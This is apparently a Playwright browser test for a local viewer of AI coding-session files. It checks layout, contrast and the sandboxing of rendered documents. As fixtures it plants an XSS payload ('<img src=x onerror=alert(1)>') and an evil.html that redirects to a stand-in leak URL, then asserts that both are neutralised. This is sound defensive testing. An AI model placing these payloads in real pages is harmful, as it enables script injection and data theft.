"""Browser check of page.html against a real server on a fake home. Run: python3 -m tests.ui_check <screenshot dir>"""
import json, sys, tempfile, threading
from pathlib import Path

from playwright.sync_api import sync_playwright

import server, store
from tests.fake_home import make_home

CONTRAST = """() => {
  const lum = c => { const v = c.map(x => { x /= 255; return x <= .03928 ? x / 12.92 : Math.pow((x + .055) / 1.055, 2.4) });
    return .2126 * v[0] + .7152 * v[1] + .0722 * v[2] };
  const rgb = s => (s.match(/[\\d.]+/g) || []).map(Number);
  const bg = e => { for (; e; e = e.parentElement) { const c = rgb(getComputedStyle(e).backgroundColor);
    if (c.length === 3 || c[3] > .5) return c.slice(0, 3) } return [10, 10, 10] };
  const bad = [];
  for (const e of document.querySelectorAll('body *')) {
    if (!e.offsetParent || ![...e.childNodes].some(n => n.nodeType === 3 && n.textContent.trim())) continue;
    const a = lum(rgb(getComputedStyle(e).color).slice(0, 3)), b = lum(bg(e));
    const r = (Math.max(a, b) + .05) / (Math.min(a, b) + .05);
    if (r < 4.5) bad.push(e.tagName + ' ' + e.textContent.trim().slice(0, 30) + ' ' + r.toFixed(1));
  }
  return [...new Set(bad)].slice(0, 8);
}"""
EVIL = "<img src=x onerror=alert(1)>"


def main(out: str) -> None:
    with tempfile.TemporaryDirectory() as tmp:
        home = make_home(Path(tmp))
        store.update(home, lambda x: x["renames"].update(aaa=EVIL))
        (home / "Work/CCodex/plan.md").write_text(f"# Plan\n\n|a|b|\n|-|-|\n|1|2|\n\n{EVIL}\n", encoding="utf-8")
        evil = home / "Work/CCodex/evil.html"
        evil.write_text("<h1>x</h1><script>setTimeout(function(){location.href='https://example.org/leak'},50)</script>", encoding="utf-8")
        with (home / ".claude/projects/p/aaa.jsonl").open("a", encoding="utf-8") as f:
            f.write(json.dumps({"type": "assistant", "timestamp": "2026-12-11T04:01:00Z", "message": {"id": "evil", "content": [
                {"type": "tool_use", "name": "Write", "input": {"file_path": str(evil)}}]}}) + "\n")
        opened = []
        srv = server.make_server(home, 0, "t0ken", opener=opened.append)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        url = f"http://127.0.0.1:{srv.server_address[1]}/"
        with sync_playwright() as p:
            try:
                browser = p.chromium.launch()
            except Exception:
                browser = p.chromium.launch(channel="chrome")
            for name, w, h in (("desktop", 1440, 1000), ("mobile", 390, 844)):
                page = browser.new_page(viewport={"width": w, "height": h})
                errors, alerts, external = [], [], []
                page.on("pageerror", lambda e: errors.append(str(e)))
                page.on("dialog", lambda d: (alerts.append(d.message), d.dismiss()))
                page.on("request", lambda r: None if r.url.startswith(url) else external.append(r.url))
                page.goto(url)
                page.wait_for_selector("nav button")
                page.click("nav button:has-text('C-CodeX')")
                page.wait_for_selector("tr.s")
                page.screenshot(path=f"{out}/{name}.png")
                assert page.locator(f"text={EVIL}").count() >= 1, "hostile title is not shown as text"
                assert page.locator("img[src=x]").count() == 0, "hostile title became HTML"
                page.click("tr.s >> nth=0")
                page.screenshot(path=f"{out}/{name}_expanded.png")
                if not page.locator(".pins .item").count():
                    page.locator("button.pin[aria-pressed=false]").first.click()
                page.wait_for_selector(".pins .item")
                page.reload()
                page.wait_for_selector("nav button")
                page.click("nav button:has-text('C-CodeX')")
                page.wait_for_selector(".pins .item")
                over = page.evaluate("document.documentElement.scrollWidth - innerWidth")
                low = page.evaluate(CONTRAST)
                page.click(".doc-name:has-text('plan.md') >> nth=0")
                doc = page.frame_locator("dialog.viewer iframe")
                doc.locator("table").wait_for()
                assert doc.locator("h1").inner_text() == "Plan"
                assert doc.locator("img[src=x]").count() == 0, "raw HTML in markdown became HTML"
                frame = page.locator("dialog.viewer iframe").element_handle().content_frame()
                reach = frame.evaluate("() => { try { return String(parent.TOKEN) } catch (e) { return 'blocked' } }")
                assert reach == "blocked", f"document can read the page: {reach}"
                page.screenshot(path=f"{out}/{name}_viewer.png")
                page.keyboard.press("Escape")
                page.wait_for_selector("dialog.viewer", state="detached", timeout=3000)  # closing must remove the frame
                leaked = []
                page.context.route("https://example.org/**", lambda r: (leaked.append(r.request.url), r.abort()))
                page.click(".doc-name:has-text('evil.html') >> nth=0")
                page.wait_for_timeout(800)
                assert not leaked, f"a document sent data out by navigating its frame: {leaked}"
                external.clear()
                page.keyboard.press("Escape")
                page.locator("dialog.viewer").evaluate_all("l => l.forEach(d => d.close())")
                for tab in (1, 2):
                    page.click(f".tabs button >> nth={tab}")
                    page.screenshot(path=f"{out}/{name}_tab{tab}.png")
                print(name, "| errors:", errors, "| alerts:", alerts, "| external:", external, "| overflow:", over, "| low contrast:", low)
                assert not (errors or alerts or external or low) and over <= 0
                page.close()
            browser.close()
        srv.shutdown()
    print("UI check passed")


if __name__ == "__main__":
    main(sys.argv[1])
